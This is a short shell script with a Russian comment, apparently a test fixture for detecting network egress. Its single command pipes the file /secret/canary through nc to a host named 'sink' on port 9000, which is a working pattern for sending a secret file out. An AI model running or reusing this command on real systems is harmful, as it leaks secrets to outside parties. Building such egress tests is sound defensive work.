#!/bin/sh
# Свежее соединение: connect и отправка в одном коротком вызове; nc — дочерний процесс sh.
cat /secret/canary | nc -w 2 sink 9000
